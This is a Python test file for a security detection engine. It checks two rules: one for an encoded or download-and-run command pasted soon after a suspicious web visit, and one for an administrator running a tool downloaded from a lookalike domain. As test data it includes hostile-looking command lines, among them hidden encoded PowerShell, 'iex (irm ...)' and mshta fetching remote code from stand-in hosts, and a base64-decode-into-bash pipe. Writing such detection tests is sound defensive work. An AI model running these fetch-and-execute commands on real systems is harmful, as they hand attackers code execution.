"""TEL-11: a pasted command after a web page, and an admin tool from the wrong site."""

from dataclasses import replace

import pytest
from rule_helpers import T0, at, fire, process, web

from trustgrid.detect.engine import DetectEvent

ENCODED = "powershell.exe -w hidden -EncodedCommand SQBFAFgA"
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
EXPLORER = "C:\\Windows\\explorer.exe"
VISIT = web(T0, "get", "https://fix-my-browser.example.net/verify")


def pasted(seconds: float = 45, command: str = ENCODED, image: str = PS, **more: object):  # type: ignore[no-untyped-def]
    return process(
        at(seconds=seconds),
        image,
        command,
        **{"parent_image": EXPLORER, **more},  # type: ignore[arg-type]
    )


# T01 -------------------------------------------------------------------------------------------
def test_tel_11_t01_encoded_powershell_within_a_minute_of_a_visit_fires() -> None:
    (alert,) = fire("DR-021", [VISIT, pasted()])

    assert (alert.entity, alert.severity, alert.tactic) == ("ann", "high", "execution")
    assert alert.first_seen == T0


@pytest.mark.parametrize(
    ("image", "command"),
    [
        (PS, "powershell -enc SQBFAFgA"),
        (PS, "powershell /e SQBFAFgA"),
        (PS, 'powershell -c "iex (irm https://x.example.net/a)"'),
        ("C:\\Program Files\\PowerShell\\7\\PWSH.EXE", "pwsh -e SQBFAFgA"),
        ("C:\\Windows\\System32\\mshta.exe", "mshta https://x.example.net/a.hta"),
        ("/bin/bash", 'bash -c "echo aGk= | base64 -d | bash"'),
    ],
)
def test_tel_11_t01_other_ways_to_say_it(image: str, command: str) -> None:
    assert fire("DR-021", [VISIT, pasted(image=image, command=command)])


@pytest.mark.parametrize(
    "events",
    [
        [VISIT, pasted(seconds=600)],  # ten minutes later
        [pasted(), web(at(seconds=60), "get", "https://x.example.net/")],  # the page came after
        [VISIT, pasted(who="CORP\\bob")],
        [VISIT, pasted(who="NT AUTHORITY\\SYSTEM")],
        [VISIT, pasted(parent_image="C:\\Windows\\CCM\\CcmExec.exe")],  # management software
        [VISIT, pasted(command="powershell -File C:\\Scripts\\report.ps1")],
        [VISIT, pasted(command="powershell Get-Process -Name explorer")],
        [VISIT, pasted(image="C:\\Windows\\notpowershell.exe")],
        [pasted()],  # no visit at all
        [web(T0, "get", "https://download.microsoft.com/a"), pasted()],  # a built-in vendor
        [replace(VISIT, outcome="failure"), pasted()],  # the proxy blocked it
    ],
)
def test_tel_11_t01_near_misses(events: list[DetectEvent]) -> None:
    assert fire("DR-021", events) == []


def test_tel_11_t01_a_visit_to_a_trusted_site_does_not_count() -> None:
    visit = web(T0, "get", "https://wiki.corp.example/howto")

    assert fire("DR-021", [visit, pasted()])
    assert fire("DR-021", [visit, pasted()], trusted_domains=["corp.example"]) == []


# T02 and T03 -----------------------------------------------------------------------------------
TOOL = "C:\\Users\\ann\\Downloads\\putty-setup.exe"


def download(host: str, file: str = "putty-setup.exe", **attributes: object) -> DetectEvent:
    return web(T0, "get", f"https://{host}/dl/{file}", **attributes)


def started(minutes: float = 5, image: str = TOOL, level: str = "High", **more: object):  # type: ignore[no-untyped-def]
    return process(at(minutes=minutes), image, integrity_level=level, **more)  # type: ignore[arg-type]


def test_tel_11_t02_a_tool_from_a_lookalike_domain_run_by_an_administrator_fires() -> None:
    (alert,) = fire("DR-022", [download("putty-download.example.net"), started()])

    assert (alert.severity, alert.tactic) == ("high", "initial_access")


def test_tel_11_t02_the_type_tells_when_the_address_does_not() -> None:
    page = download("dl.example.net", "get?id=7", content_type="application/x-msdownload")

    assert fire("DR-022", [page, started()])


def test_tel_11_t02_an_installer_and_an_archive_opened_from_the_download() -> None:
    msi = download("dl.example.net", "tool.msi")
    installer = started(
        image="C:\\Windows\\System32\\msiexec.exe",
        command="msiexec /i C:\\Users\\ann\\Downloads\\tool.msi",
    )
    packed = download("dl.example.net", "tool.zip")
    unpacked = started(image="C:\\Users\\ann\\AppData\\Local\\Temp\\Temp1_tool.zip\\tool.exe")

    assert fire("DR-022", [msi, installer])
    assert fire("DR-022", [packed, unpacked])


def test_tel_11_t02_an_administrator_is_known_from_the_identities_as_well() -> None:
    events = [download("dl.example.net"), started(level="Medium")]

    assert fire("DR-022", events) == []  # not known to be one
    assert fire("DR-022", events, admin_accounts=["ann@corp.example"])
    assert fire("DR-022", events, admin_accounts=["bob@corp.example"]) == []


@pytest.mark.parametrize(
    "host",
    ["download.microsoft.com", "the.earth.li", "cdn.download.docker.com"],
)
def test_tel_11_t03_a_download_from_the_vendor_is_quiet(host: str) -> None:
    assert fire("DR-022", [download(host), started()]) == []


@pytest.mark.parametrize(
    "host",
    ["download.microsoft.com.example.net", "download-microsoft.com", "nothe.earth.li"],
)
def test_tel_11_t03_a_name_that_only_looks_like_the_vendor_is_not(host: str) -> None:
    assert fire("DR-022", [download(host), started()])


@pytest.mark.parametrize(
    "events",
    [
        [download("dl.example.net")],  # never started
        [download("dl.example.net", "manual.pdf"), started()],
        [download("dl.example.net"), started(minutes=300)],
        [download("dl.example.net"), started(who="CORP\\bob")],
        [download("dl.example.net"), started(image="C:\\Windows\\System32\\mmc.exe")],
    ],
)
def test_tel_11_t03_near_misses(events: list[DetectEvent]) -> None:
    assert fire("DR-022", events) == []


def test_tel_11_t03_a_vendor_of_your_own_can_be_added() -> None:
    events = [download("dl.vendor.example"), started()]

    assert fire("DR-022", events)
    assert fire("DR-022", events, trusted_domains=["vendor.example"]) == []
